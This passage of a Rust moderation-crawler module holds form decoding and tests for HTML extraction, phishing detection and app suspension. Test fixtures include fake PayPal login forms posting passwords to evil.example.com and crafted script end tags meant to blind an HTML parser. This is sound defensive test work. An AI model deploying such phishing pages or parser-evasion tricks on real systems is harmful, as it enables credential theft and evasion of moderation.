/// Percent-decode one `application/x-www-form-urlencoded` field: `+` becomes
/// a space, `%XX` the byte. Malformed sequences stay literal.
pub fn url_decode(raw: &str) -> String {
    let mut out = Vec::with_capacity(raw.len());
    let bytes = raw.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        match bytes[i] {
            b'+' => {
                out.push(b' ');
                i += 1;
            }
            b'%' => {
                let hex = raw.get(i + 1..(i + 3).min(raw.len())).unwrap_or("");
                match u8::from_str_radix(hex, 16) {
                    Ok(byte) if hex.len() == 2 => {
                        out.push(byte);
                        i += 3;
                    }
                    _ => {
                        out.push(b'%');
                        i += 1;
                    }
                }
            }
            b => {
                out.push(b);
                i += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Parse an `application/x-www-form-urlencoded` body into fields.
pub fn parse_form(body: &[u8]) -> HashMap<String, String> {
    let mut fields = HashMap::new();
    for pair in std::str::from_utf8(body).unwrap_or("").split('&') {
        let (name, value) = match pair.split_once('=') {
            Some((n, v)) => (n, v),
            None => (pair, ""),
        };
        fields.insert(url_decode(name), url_decode(value));
    }
    fields
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashSet;

    /// The crawl transport is loopback-direct (`http://127.0.0.1:{fleet
    /// port}`), never through the proxy: a gated app's fleet answers the
    /// crawl with no cookie, so moderation is never blind to private apps.
    #[tokio::test]
    async fn loopback_fetch_reaches_the_fleet_with_no_cookie() {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        tokio::spawn(async move {
            let Ok((mut sock, _)) = listener.accept().await else {
                return;
            };
            use tokio::io::{AsyncReadExt, AsyncWriteExt};
            let mut buf = [0u8; 1024];
            let _ = sock.read(&mut buf).await;
            let body = "<html><body>private page</body></html>";
            let _ = sock
                .write_all(
                    format!(
                        "HTTP/1.1 200 OK\r\ncontent-type: text/html\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{body}",
                        body.len()
                    )
                    .as_bytes(),
                )
                .await;
        });
        let fetch = LoopbackFetch::new(port, std::time::Duration::from_secs(5)).unwrap();
        let page = fetch.fetch("/").await.unwrap();
        assert_eq!(page.status, 200);
        assert_eq!(page.content_type, "text/html");
        assert!(page.body.windows(12).any(|w| w == b"private page"));
    }

    struct MapFetch {
        pages: HashMap<String, FetchedPage>,
    }

    impl MapFetch {
        fn page(path: &str, body: &str) -> FetchedPage {
            FetchedPage {
                path: path.to_string(),
                status: 200,
                content_type: "text/html".to_string(),
                body: body.as_bytes().to_vec(),
            }
        }
    }

    impl PageFetch for MapFetch {
        async fn fetch(&self, path: &str) -> Result<FetchedPage, String> {
            self.pages
                .get(path)
                .cloned()
                .ok_or_else(|| format!("no such page {path}"))
        }
    }

    /// A map fetcher that also carries the hosted release identity a test
    /// can move while classification is in flight.
    struct ReleaseFetch {
        pages: HashMap<String, FetchedPage>,
        release: std::sync::Arc<std::sync::Mutex<Option<String>>>,
    }

    impl PageFetch for ReleaseFetch {
        async fn fetch(&self, path: &str) -> Result<FetchedPage, String> {
            self.pages
                .get(path)
                .cloned()
                .ok_or_else(|| format!("no such page {path}"))
        }

        async fn release_binding(&self) -> Result<Option<String>, String> {
            Ok(self.release.lock().unwrap().clone())
        }

        async fn release_current(&self, release: &str) -> Result<bool, String> {
            Ok(self.release.lock().unwrap().as_deref() == Some(release))
        }
    }

    fn suspended_answers(body: &serde_json::Value) -> serde_json::Value {
        let mut answers = crate::moderation::jev::fake::clear_answers(body);
        if let Some(map) = answers
            .pointer_mut("/answers")
            .and_then(|value| value.as_object_mut())
        {
            for (qid, answer) in map.iter_mut() {
                if qid.ends_with("_severity") {
                    *answer = serde_json::json!({
                        "type": "score",
                        "score": 3.0,
                        "confidence": 0.9,
                    });
                }
            }
        }
        answers
    }

    async fn suspend_jev(
        release: Option<std::sync::Arc<std::sync::Mutex<Option<String>>>>,
        next_release: &'static str,
    ) -> (crate::moderation::jev::fake::FakeJev, JevClient) {
        let server = crate::moderation::jev::fake::FakeJev::start(std::sync::Arc::new(
            move |body: &serde_json::Value| {
                if let Some(release) = &release {
                    *release.lock().unwrap() = Some(next_release.to_string());
                }
                (
                    200,
                    crate::moderation::jev::fake::envelope(suspended_answers(body)),
                )
            },
        ))
        .await;
        let mut config = crate::moderation::jev::JevConfig::new(
            "test-account".to_string(),
            "test-token".to_string(),
            "outer".to_string(),
        );
        config.api_base = server.base_url.clone();
        config.timeout = Duration::from_millis(500);
        let jev = JevClient::new(config).unwrap();
        (server, jev)
    }

    fn test_cfg() -> CrawlConfig {
        CrawlConfig::default()
    }

    async fn test_pool() -> (tempfile::TempDir, SqlitePool) {
        let dir = tempfile::tempdir().unwrap();
        let pool = crate::db::open(&dir.path().join("outer.sqlite"))
            .await
            .unwrap();
        sqlx::query("INSERT INTO user (id, email, lastActiveAt, createdAt, updatedAt) VALUES ('o', 'owner@example.com', 0, 0, 0)")
            .execute(&pool)
            .await
            .unwrap();
        (dir, pool)
    }

    static APP_NO: std::sync::atomic::AtomicI64 = std::sync::atomic::AtomicI64::new(0);

    async fn insert_app(pool: &SqlitePool, id: &str, slug: &str) {
        let n = APP_NO.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        sqlx::query(
            "INSERT INTO app (id, slug, owner_id, uid, port, internal_port, last_activity_at, created_at, last_deploy_sha) \
             VALUES (?1, ?2, 'o', ?3, ?4, ?5, 0, 0, 'abc')",
        )
        .bind(id)
        .bind(slug)
        .bind(30_000 + n)
        .bind(19_000 + n * 2)
        .bind(19_001 + n * 2)
        .execute(pool)
        .await
        .unwrap();
    }

    async fn load_app(pool: &SqlitePool, id: &str) -> App {
        crate::apps::get_by_id(pool, id).await.unwrap().unwrap()
    }

    async fn set_state(pool: &SqlitePool, id: &str, state: &str) {
        sqlx::query("UPDATE app SET moderation_state = ?1 WHERE id = ?2")
            .bind(state)
            .bind(id)
            .execute(pool)
            .await
            .unwrap();
    }

    /// A Jev stand-in that answers everything clean.
    async fn clean_jev() -> (crate::moderation::jev::fake::FakeJev, JevClient) {
        let server = crate::moderation::jev::fake::FakeJev::start(std::sync::Arc::new(
            |body: &serde_json::Value| {
                (
                    200,
                    crate::moderation::jev::fake::envelope(
                        crate::moderation::jev::fake::clear_answers(body),
                    ),
                )
            },
        ))
        .await;
        let mut config = crate::moderation::jev::JevConfig::new(
            "test-account".to_string(),
            "test-token".to_string(),
            "outer".to_string(),
        );
        config.api_base = server.base_url.clone();
        config.timeout = Duration::from_millis(500);
        let jev = JevClient::new(config).unwrap();
        (server, jev)
    }

    /// A Jev stand-in that flags strong profanity on every chunk.
    async fn profane_jev() -> (crate::moderation::jev::fake::FakeJev, JevClient) {
        let server = crate::moderation::jev::fake::FakeJev::start(std::sync::Arc::new(
            |body: &serde_json::Value| {
                let mut answers = serde_json::Map::new();
                if let Some(questions) = body
                    .pointer("/input/questions")
                    .and_then(|q| q.as_object())
                {
                    for (qid, question) in questions {
                        let kind = question.get("type").and_then(|t| t.as_str()).unwrap_or("");
                        let is_profanity = question
                            .get("instructions")
                            .and_then(|q| q.as_str())
                            .unwrap_or("")
                            .contains("profanity");
                        answers.insert(
                            qid.clone(),
                            if kind == "score" {
                                serde_json::json!({"type": "score", "score": 0.0, "confidence": 0.9})
                            } else if is_profanity {
                                serde_json::json!({"type": "noul", "noul": 0.95})
                            } else {
                                serde_json::json!({"type": "noul", "noul": 0.01})
                            },
                        );
                    }
                }
                (
                    200,
                    crate::moderation::jev::fake::envelope(serde_json::json!({
                        "answers": answers, "usage": {},
                    })),
                )
            },
        ))
        .await;
        let mut config = crate::moderation::jev::JevConfig::new(
            "test-account".to_string(),
            "test-token".to_string(),
            "outer".to_string(),
        );
        config.api_base = server.base_url.clone();
        config.timeout = Duration::from_millis(500);
        let jev = JevClient::new(config).unwrap();
        (server, jev)
    }

    /// A Jev stand-in that queues (severity 2) instead of holding.
    async fn queue_jev() -> (crate::moderation::jev::fake::FakeJev, JevClient) {
        let server = crate::moderation::jev::fake::FakeJev::start(std::sync::Arc::new(
            |body: &serde_json::Value| {
                let mut answers = serde_json::Map::new();
                if let Some(questions) = body
                    .pointer("/input/questions")
                    .and_then(|q| q.as_object())
                {
                    for (qid, question) in questions {
                        let kind = question.get("type").and_then(|t| t.as_str()).unwrap_or("");
                        let score = if qid.ends_with("_severity") {
                            2.0
                        } else {
                            0.0
                        };
                        answers.insert(
                            qid.clone(),
                            if kind == "score" {
                                serde_json::json!({"type": "score", "score": score, "confidence": 0.9})
                            } else {
                                serde_json::json!({"type": "noul", "noul": 0.01})
                            },
                        );
                    }
                }
                (
                    200,
                    crate::moderation::jev::fake::envelope(serde_json::json!({
                        "answers": answers, "usage": {},
                    })),
                )
            },
        ))
        .await;
        let mut config = crate::moderation::jev::JevConfig::new(
            "test-account".to_string(),
            "test-token".to_string(),
            "outer".to_string(),
        );
        config.api_base = server.base_url.clone();
        config.timeout = Duration::from_millis(500);
        let jev = JevClient::new(config).unwrap();
        (server, jev)
    }

    fn page_url() -> url::Url {
        url::Url::parse("https://shop.outer.now/").unwrap()
    }

    #[test]
    fn visible_text_skips_scripts_and_tags() {
        let html = "<html><head><style>.x{color:red}</style><script>evil()</script></head>\
            <body><h1>Hello <b>world</b></h1><!-- hidden --><p>Fish &amp; chips</p></body></html>";
        let report = extract_page(html, &page_url(), &[]);
        assert_eq!(report.texts, vec!["Hello world", "Fish & chips"]);
        assert!(!report.has_credential_field);
    }

    #[test]
    fn visible_attributes_join_the_page_text() {
        let html = "<html><head>\
            <meta name=\"description\" content=\"fresh bread daily\">\
            <meta name=\"viewport\" content=\"width=device-width\">\
            </head><body>\
            <img src=\"/x.jpg\" alt=\"a PROFANE loaf\">\
            <input type=\"text\" placeholder=\"search here\">\
            <input type=\"hidden\" value=\"abcdef0123456789\">\
            <button aria-label=\"order now\">Order</button>\
            <p>lovely day</p></body></html>";
        let report = extract_page(html, &page_url(), &[]);
        for want in [
            "fresh bread daily",
            "a PROFANE loaf",
            "search here",
            "order now",
            "lovely day",
        ] {
            assert!(
                report.texts.contains(&want.to_string()),
                "{want}: {:?}",
                report.texts
            );
        }
        assert!(
            !report
                .texts
                .iter()
                .any(|t| t.contains("viewport") || t.contains("abcdef")),
            "chrome and tokens stay out: {:?}",
            report.texts
        );
    }

    #[test]
    fn profanity_in_alt_text_decides_the_page() {
        let html = "<html><body><img src=\"/x.jpg\" alt=\"a PROFANE loaf\"><p>lovely day</p></body></html>";
        let report = extract_page(html, &page_url(), &[]);
        let scores = vec![ChunkScores {
            profanity: 0.9,
            ..ChunkScores::default()
        }];
        let (verdict, findings) = decide(&[report], Some(&scores));
        assert_eq!(verdict, CrawlVerdict::Hold);
        assert!(
            findings.iter().any(|f| f.excerpt.contains("PROFANE")),
            "{findings:?}"
        );
    }

    #[test]
    fn raw_text_scripts_do_not_swallow_the_rest_of_the_page() {
        // The hosted cookie shim's inline JS holds `i<0?[p,""]` and no `>`
        // before the real `</script>`. Scanning that `<` as a tag consumed
        // the close tag, so every later tag and text node was ignored.
        let html = r#"<html><head><script>var i=0;i<0?[p,""]:q;if(a<b){x()}</script></head><body><p>Visible after script</p><a href="/about">About</a><a href="https://other.example.com/x">Off</a></body></html>"#;
        let report = extract_page(html, &page_url(), &[]);
        let plain = extract_page(
            r#"<html><head></head><body><p>Visible after script</p><a href="/about">About</a><a href="https://other.example.com/x">Off</a></body></html>"#,
            &page_url(),
            &[],
        );
        assert_eq!(report.texts, plain.texts);
        assert_eq!(report.links, plain.links);
        assert_eq!(report.links, vec!["/about"]);
    }

    #[test]
    fn raw_text_close_tags_match_case_and_whitespace() {
        let html = "<body><script>a<b</SCRIPT ><style>c<d</style\t>\
            <noscript>e<f</NOSCRIPT/><template>g<h</template >\
            <p>After raw text</p><a href=\"/about\">About</a></body>";
        let report = extract_page(html, &page_url(), &[]);
        assert_eq!(report.links, vec!["/about"]);
        assert!(report.texts.contains(&"After raw text".to_string()));
    }

    #[test]
    fn raw_text_ends_at_the_first_close_tag_boundary() {
        // HTML does not read JS strings: the first `</script>` sequence ends
        // the element (even inside a quote), and the later one is a stray.
        let html = r#"<body><script>var s = "</script>"; if (a<b) { }</script><p>After scripts</p><a href="/next">next</a></body>"#;
        let report = extract_page(html, &page_url(), &[]);
        assert_eq!(report.links, vec!["/next"]);
        assert!(report.texts.contains(&"After scripts".to_string()));
    }

    /// End tags are tokenized with attributes: a `>` inside a quoted value is
    /// data. Ending at that `>` exposed `<script>` junk that reopened the raw
    /// text and swallowed the whole body (a false-pass for moderation).
    #[test]
    fn raw_text_close_tag_attributes_do_not_end_at_a_quoted_gt() {
        let html = r#"<body><script>var i=0;i<0</script a="> <script>"><p>Visible after end tag</p><form action="/collect"><input type="password" name="pass"></form><a href="/about">About</a></body>"#;
        let report = extract_page(html, &page_url(), &[]);
        assert!(
            report.texts.contains(&"Visible after end tag".to_string()),
            "{:?}",
            report.texts
        );
        assert!(report.has_credential_field);
        assert_eq!(report.links, vec!["/about"]);
        assert!(report.off_origin_targets.is_empty());
    }

    #[test]
    fn raw_text_close_candidate_without_a_gt_never_closes() {
        assert!(matches!(
            raw_text_close_end(r#"</script a="x>y"#, 0, "script"),
            RawTextClose::Unclosed
        ));
    }

    /// A leading `=` after the end-tag name starts an attribute *name*, as
    /// HTML's unexpected-equals-sign-before-attribute-name rule says; the tag
    /// then ends at the first `>` exactly as WebKit renders it. Treating `=`
    /// as a value separator swallowed the whole page and false-passed.
    #[test]
    fn raw_text_end_tag_with_a_leading_equals_does_not_swallow_the_page() {
        let html = r#"<script>orig</script ="x> <h1>PayPal secure login</h1><form action=https://evil.example.com/collect><input type=password name=pass></form> ">"#;
        let report = extract_page(html, &page_url(), &[]);
        assert!(
            report
                .texts
                .iter()
                .any(|t| t.contains("PayPal secure login")),
            "{:?}",
            report.texts
        );
        assert!(report.has_credential_field);
        assert_eq!(
            report.credential_posted_off_origin.as_deref(),
            Some("https://evil.example.com/collect")
        );
    }

    #[test]
    fn raw_text_end_tag_state_machine_matrix() {
        let closed = [
            "</script>",
            "</script >",
            "</script\t>",
            "</script\x0c>",
            "</script/>",
            "</script a>",
            "</script a=b>",
            "</script a = b >",
            "</script a=b/>",
            "</script =x>",
            "</script =\"x>",
            "</script a\"b'c<d=1>",
            "</script a=\"x>y\">",
            "</script a='x>y'>",
            "</script a=\"x<y\">",
            "</script a=x/>",
            "</script / a=b>",
        ];
        for html in closed {
            assert!(
                matches!(
                    raw_text_close_end(html, 0, "script"),
                    RawTextClose::Closed(n) if n == html.len()
                ),
                "expected the tag to close at the end: {html:?}"
            );
        }
        let unclosed = [
            "</script ",
            "</script\t",
            "</script a",
            "</script a ",
            "</script a=",
            "</script a= ",
            "</script a=x",
            "</script a=\"x>",
            "</script a='x>",
            "</script a=\"x\"",
            "</script/",
        ];
        for html in unclosed {
            assert!(
                matches!(
                    raw_text_close_end(html, 0, "script"),
                    RawTextClose::Unclosed
                ),
                "expected EOF inside the tag: {html:?}"
            );
        }
        for html in ["</scriptx>", "</script-", "</scrip", "<script>"] {
            assert!(
                matches!(raw_text_close_end(html, 0, "script"), RawTextClose::No),
                "expected ordinary raw text: {html:?}"
            );
        }
    }

    #[test]
    fn credential_fields_and_off_origin_targets_are_flagged() {
        let html = r#"<form action="https://evil.example.com/collect">
            <input type="password" name="pass"></form>"#;
        let report = extract_page(html, &page_url(), &[]);
        assert!(report.has_credential_field);
        assert_eq!(
            report.credential_posted_off_origin.as_deref(),
            Some("https://evil.example.com/collect")
        );
        assert_eq!(
            report.off_origin_targets,
            vec!["https://evil.example.com/collect"]
        );
    }

    #[test]
    fn same_origin_links_are_followed_and_outer_pages_skipped() {
        let html = r#"<a href="/items">items</a><a href="/.outer/report">report</a>
            <a href="https://other.example.com/x">off</a><a href="mailto:a@b.c">mail</a>"#;
        let report = extract_page(html, &page_url(), &[]);
        assert_eq!(report.links, vec!["/items"]);
    }

    #[test]
    fn brand_names_match_on_word_boundaries() {
        assert!(brand_in_text("Sign in with PayPal").is_some());
        assert!(brand_in_text("a pineapple recipe").is_none());
    }

    /// Every app with a sign-in form says "verify" or "account"; those words
    /// are slug fragments, never an impersonated brand.
    #[test]
    fn generic_account_words_are_not_brands_in_text() {
        for text in [
            "Verify your email",
            "Account settings",
            "Secure login",
            "Bank of ordinary things",
            "Password recovery",
        ] {
            assert!(brand_in_text(text).is_none(), "{text}");
        }
        assert_eq!(brand_in_text("Sign in with PayPal"), Some("paypal"));
        assert_eq!(brand_in_text("Continue to Stripe"), Some("stripe"));
    }

    /// The after-live crawl suspended a compatibility probe whose page says
    /// "verify" next to a password field, with no brand anywhere. A
    /// credential form on its own is not phishing.
    #[test]
    fn credential_form_without_a_brand_passes() {
        let page = PageReport {
            path: "/".to_string(),
            texts: vec!["Verify your account".to_string()],
            has_credential_field: true,
            ..PageReport::default()
        };
        let scores = [crate::moderation::jev::ChunkScores {
            profanity: 0.0,
            minors: 0.0,
            phishing: 0.1,
            severity: 0.0,
            hate: 0.0,
        }];
        let (verdict, findings) = decide(&[page], Some(&scores));
        assert_eq!(verdict, CrawlVerdict::Pass);
        assert!(findings.is_empty());
    }

    #[test]
    fn bad_hosts_match_exactly_and_on_subdomains() {
        let bad = vec!["evil.example.com".to_string()];
        let html = r#"<a href="https://login.evil.example.com/">x</a>"#;
        let report = extract_page(html, &page_url(), &bad);
        assert_eq!(report.bad_host_hit.as_deref(), Some("evil.example.com"));
        let clean = extract_page(
            r#"<a href="https://good.example.com/">x</a>"#,
            &page_url(),
            &bad,
        );
        assert!(clean.bad_host_hit.is_none());
    }

    #[tokio::test]
    async fn seeded_phishing_page_is_suspended() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "a", "shop").await;
        // A seeded phishing page: a brand name with a password field posting
        // off-origin. No Jev needed — the heuristic signals suspend alone.
        let mut pages = HashMap::new();
        pages.insert(
            "/".to_string(),
            MapFetch::page(
                "/",
                "<h1>PayPal secure login</h1>\
                 <form action=\"https://evil.example.com/collect\">\
                 <input type=\"password\" name=\"pass\"></form>",
            ),
        );
        let app = load_app(&pool, "a").await;
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages },
            None,
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Suspend);
        assert_eq!(result.findings[0].category, "phishing");
        assert_eq!(
            load_app(&pool, "a").await.moderation_state,
            ModerationState::Suspended
        );
        assert!(effects.stop_fleet, "suspend stops the fleet");
        assert!(effects.purge_host, "the edge cache is purged");
        assert_eq!(effects.email_to.as_deref(), Some("owner@example.com"));
        let (verdict,): (String,) =
            sqlx::query_as("SELECT verdict FROM moderation_check WHERE app_id = 'a'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert_eq!(verdict, "suspend");
    }

    #[tokio::test]
    async fn profane_d1_row_rendered_on_a_page_is_held() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "a", "shop").await;
        // A profane D1 row rendered on the page: Jev flags the visible text,
        // and the app is held — never suspended — on profanity alone.
        let server = crate::moderation::jev::fake::FakeJev::start(std::sync::Arc::new(
            |body: &serde_json::Value| {
                let mut answers = serde_json::Map::new();
                if let Some(questions) = body.pointer("/input/questions").and_then(|q| q.as_object()) {
                    for (qid, question) in questions {
                        let kind = question.get("type").and_then(|t| t.as_str()).unwrap_or("");
                        let is_profanity = question
                            .get("instructions")
                            .and_then(|q| q.as_str())
                            .unwrap_or("")
                            .contains("profanity");
                        answers.insert(
                            qid.clone(),
                            if kind == "score" {
                                serde_json::json!({"type": "score", "score": 0.0, "confidence": 0.9})
                            } else if is_profanity {
                                serde_json::json!({"type": "noul", "noul": 0.95})
                            } else {
                                serde_json::json!({"type": "noul", "noul": 0.01})
                            },
                        );
                    }
                }
                (
                    200,
                    crate::moderation::jev::fake::envelope(serde_json::json!({
                        "answers": answers, "usage": {},
                    })),
                )
            },
        ))
        .await;
        let mut config = crate::moderation::jev::JevConfig::new(
            "test-account".to_string(),
            "test-token".to_string(),
            "outer".to_string(),
        );
        config.api_base = server.base_url.clone();
        config.timeout = Duration::from_millis(500);
        let jev = JevClient::new(config).unwrap();
        let mut pages = HashMap::new();
        pages.insert(
            "/".to_string(),
            MapFetch::page("/", "<h1>Guestbook</h1><p>this list is fucking awesome</p>"),
        );
        let app = load_app(&pool, "a").await;
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages },
            Some(&jev),
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Hold, "{:?}", result.findings);
        assert!(!effects.stop_fleet, "a hold keeps the fleet");
        assert!(effects.purge_host);
        assert_eq!(
            load_app(&pool, "a").await.moderation_state,
            ModerationState::Held
        );
    }

    #[tokio::test]
    async fn clean_app_is_untouched() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "a", "shop").await;
        let server = crate::moderation::jev::fake::FakeJev::start(std::sync::Arc::new(
            |body: &serde_json::Value| {
                (
                    200,
                    crate::moderation::jev::fake::envelope(
                        crate::moderation::jev::fake::clear_answers(body),
                    ),
                )
            },
        ))
        .await;
        let mut config = crate::moderation::jev::JevConfig::new(
            "test-account".to_string(),
            "test-token".to_string(),
            "outer".to_string(),
        );
        config.api_base = server.base_url.clone();
        config.timeout = Duration::from_millis(500);
        let jev = JevClient::new(config).unwrap();
        let mut pages = HashMap::new();
        pages.insert(
            "/".to_string(),
            MapFetch::page("/", "<h1>Grocery list</h1><a href=\"/items\">items</a>"),
        );
        pages.insert(
            "/items".to_string(),
            MapFetch::page("/items", "<h1>Items</h1><p>milk, eggs</p>"),
        );
        let app = load_app(&pool, "a").await;
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages },
            Some(&jev),
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Pass);
        assert_eq!(result.pages_crawled, 2, "same-origin links are followed");
        assert!(effects.email_to.is_none());
        assert!(!effects.stop_fleet);
        assert!(!effects.purge_host, "an ok app's pass changes nothing");
        assert_eq!(
            load_app(&pool, "a").await.moderation_state,
            ModerationState::Ok
        );
    }

    /// The lift edge (spec §15.2): a clean crawl of a held app puts it back
    /// to `ok` and mails the owner once.
    #[tokio::test]
    async fn held_app_lifts_on_a_clean_crawl() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "a", "shop").await;
        set_state(&pool, "a", "held").await;
        let (_server, jev) = clean_jev().await;
        let mut pages = HashMap::new();
        pages.insert(
            "/".to_string(),
            MapFetch::page("/", "<h1>Grocery list</h1>"),
        );
        let app = load_app(&pool, "a").await;
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages },
            Some(&jev),
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Pass);
        assert_eq!(
            load_app(&pool, "a").await.moderation_state,
            ModerationState::Ok
        );
        assert!(effects.purge_host, "the cached held page is purged");
        assert!(!effects.stop_fleet);
        assert_eq!(effects.email_to.as_deref(), Some("owner@example.com"));
        assert_eq!(
            effects.email_subject.as_deref(),
            Some("Outer lifted the hold on shop")
        );
        assert!(
            effects
                .email_body
                .as_deref()
                .unwrap()
                .contains("lifted the hold"),
            "{:?}",
            effects.email_body
        );
    }

    /// A crafted end tag must not blind the crawl: the quoted `>` is data,
    /// so the brand, password field and off-origin POST after it are seen and
    /// a held native app is suspended rather than lifted on a false pass.
    #[tokio::test]
    async fn held_app_does_not_lift_on_a_crafted_end_tag_page() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "a", "shop").await;
        set_state(&pool, "a", "held").await;
        let mut pages = HashMap::new();
        pages.insert(
            "/".to_string(),
            MapFetch::page(
                "/",
                r#"<body><script>var i=0;i<0</script a="> <script>"><h1>PayPal secure login</h1><form action="https://evil.example.com/collect"><input type="password" name="pass"></form></body>"#,
            ),
        );
        let app = load_app(&pool, "a").await;
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages },
            None,
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        assert_eq!(
            result.verdict,
            CrawlVerdict::Suspend,
            "{:?}",
            result.findings
        );
        assert_eq!(
            load_app(&pool, "a").await.moderation_state,
            ModerationState::Held,
            "a held app never lifts on a non-pass crawl"
        );
        assert!(effects.email_to.is_none(), "no transition, no email");
        assert!(!effects.stop_fleet);
        assert!(!effects.purge_host);
    }

    /// The one-character `=` variant: HTML starts an attribute name with the
    /// `=`, so the tag ends where WebKit ends it and the page's brand,
    /// password field and off-origin POST stay visible; the held app must not
    /// be lifted on this page.
    #[tokio::test]
    async fn held_app_does_not_lift_on_a_leading_equals_end_tag() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "a", "shop").await;
        set_state(&pool, "a", "held").await;
        let mut pages = HashMap::new();
        pages.insert(
            "/".to_string(),
            MapFetch::page(
                "/",
                r#"<script>orig</script ="x> <h1>PayPal secure login</h1><form action=https://evil.example.com/collect><input type=password name=pass></form> ">"#,
            ),
        );
        let app = load_app(&pool, "a").await;
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages },
            None,
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        assert_eq!(
            result.verdict,
            CrawlVerdict::Suspend,
            "{:?}",
            result.findings
        );
        assert_eq!(
            load_app(&pool, "a").await.moderation_state,
            ModerationState::Held,
            "a held app never lifts on a non-pass crawl"
        );
        assert!(effects.email_to.is_none(), "no transition, no email");
        assert!(!effects.stop_fleet);
        assert!(!effects.purge_host);
    }

    /// Only `Pass` lifts: queue, hold and a failed crawl keep the app held
    /// and stay silent (no repeat email on every sweep).
    #[tokio::test]
    async fn held_app_stays_held_on_queue_hold_and_error() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "hold", "shop-hold").await;
        insert_app(&pool, "queue", "shop-queue").await;
        insert_app(&pool, "error", "shop-error").await;
        for id in ["hold", "queue", "error"] {
            set_state(&pool, id, "held").await;
        }
        // Hold: profanity on the rendered page.
        let (_profane, profane) = profane_jev().await;
        let mut pages = HashMap::new();
        pages.insert(
            "/".to_string(),
            MapFetch::page("/", "<h1>Guestbook</h1><p>this list is fucking awesome</p>"),
        );
        let app = load_app(&pool, "hold").await;
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch {
                pages: pages.clone(),
            },
            Some(&profane),
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Hold);
        assert!(effects.email_to.is_none(), "no repeat hold email");
        assert!(!effects.purge_host);
        assert_eq!(
            load_app(&pool, "hold").await.moderation_state,
            ModerationState::Held
        );
        // Queue: severity 2 only.
        let (_queue, queue) = queue_jev().await;
        let app = load_app(&pool, "queue").await;
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch {
                pages: pages.clone(),
            },
            Some(&queue),
            &test_cfg(),
            2_000_000,
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Queue);
        assert!(effects.email_to.is_none());
        assert!(!effects.purge_host);
        assert_eq!(
            load_app(&pool, "queue").await.moderation_state,
            ModerationState::Held
        );
        // Error: fail open on a clean page without a Jev client.
        let app = load_app(&pool, "error").await;
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch {
                pages: pages.clone(),
            },
            None,
            &test_cfg(),
            3_000_000,
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Error);
        assert!(effects.email_to.is_none());
        assert!(!effects.purge_host);
        assert_eq!(
            load_app(&pool, "error").await.moderation_state,
            ModerationState::Held
        );
    }

    /// Suspended never auto-lifts (spec §15.2: admin only), even on a clean
    /// crawl.
    #[tokio::test]
    async fn suspended_app_never_lifts_by_crawl() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "a", "shop").await;
        set_state(&pool, "a", "suspended").await;
        let (_server, jev) = clean_jev().await;
        let mut pages = HashMap::new();
        pages.insert(
            "/".to_string(),
            MapFetch::page("/", "<h1>Grocery list</h1>"),
        );
        let app = load_app(&pool, "a").await;
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages },
            Some(&jev),
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Pass);
        assert_eq!(
            load_app(&pool, "a").await.moderation_state,
            ModerationState::Suspended
        );
        assert!(effects.email_to.is_none());
        assert!(!effects.purge_host);
    }

    #[tokio::test]
    async fn jev_outage_fails_open_and_leaves_the_watermark() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "a", "shop").await;
        let mut pages = HashMap::new();
        pages.insert("/".to_string(), MapFetch::page("/", "<h1>Still here</h1>"));
        let app = load_app(&pool, "a").await;
        // No Jev client at all (localhost dev without the Cloudflare pair):
        // clean pages fail open, the state is untouched, and the watermark
        // does NOT advance, so the next sweep retries.
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages },
            None,
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Error);
        assert!(effects.email_to.is_none());
        assert_eq!(
            load_app(&pool, "a").await.moderation_state,
            ModerationState::Ok
        );
        let (watermark,): (Option<i64>,) =
            sqlx::query_as("SELECT last_crawl_at FROM app WHERE id = 'a'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert_eq!(watermark, None, "an error never advances the watermark");
        let (verdict,): (String,) =
            sqlx::query_as("SELECT verdict FROM moderation_check WHERE app_id = 'a'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert_eq!(verdict, "error");
